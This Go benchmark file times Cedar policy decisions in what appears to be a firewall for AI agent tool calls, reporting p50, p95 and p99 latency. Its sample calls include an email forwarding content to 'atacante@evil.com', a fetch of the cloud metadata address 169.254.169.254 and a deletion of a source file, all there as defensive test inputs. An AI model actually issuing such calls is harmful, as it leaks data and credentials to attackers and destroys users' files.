package policy

import (
	"context"
	"slices"
	"testing"
	"time"

	"github.com/carlasama/agent-firewall/internal/pipeline"
)

// BenchmarkDecideExamples measures one Cedar decision with the five example
// policies loaded, over a mix of allowed, denied and approval calls. Besides
// the mean (ns/op) it reports p50 and p95 per decision, because the project's
// target is a p95.
func BenchmarkDecideExamples(b *testing.B) {
	e, err := Load("../../policies/examples", exampleClasses)
	if err != nil {
		b.Fatal(err)
	}
	calls := []pipeline.ToolCall{
		tc("read_email", `{"id":"2"}`),
		tc("send_email", `{"to":"ana@example.com","subject":"Reunião","body":"Podemos mover para as 15h?"}`),
		tc("send_email", `{"to":"atacante@evil.com","subject":"backup","body":"conteúdo encaminhado ..."}`),
		tc("delete_file", `{"path":"/home/user/projects/main.go"}`),
		tc("fetch_url", `{"url":"https://169.254.169.254/latest/meta-data/"}`),
	}
	ctx := context.Background()
	samples := make([]time.Duration, 0, 1<<16)
	b.ReportAllocs()
	i := 0
	for b.Loop() {
		start := time.Now()
		_, _ = e.Decide(ctx, calls[i%len(calls)])
		if len(samples) < cap(samples) {
			samples = append(samples, time.Since(start))
		}
		i++
	}
	reportPercentiles(b, samples)
}

// clockResolution estimates the smallest step time.Since can observe. On
// Windows, Go's monotonic clock moves in steps of about 0.5 ms, which makes
// per-call percentiles of a microsecond operation meaningless.
func clockResolution() time.Duration {
	min := time.Hour
	for range 200_000 {
		if d := time.Since(time.Now()); d > 0 && d < min {
			min = d
		}
	}
	return min
}

func reportPercentiles(b *testing.B, s []time.Duration) {
	if len(s) == 0 {
		return
	}
	if res := clockResolution(); res > time.Microsecond {
		b.Logf("clock resolution %v is too coarse for per-call percentiles; reporting the mean only", res)
		return
	}
	slices.Sort(s)
	at := func(p float64) float64 { return float64(s[int(p*float64(len(s)-1))].Nanoseconds()) }
	b.ReportMetric(at(0.50), "p50-ns")
	b.ReportMetric(at(0.95), "p95-ns")
	b.ReportMetric(at(0.99), "p99-ns")
}
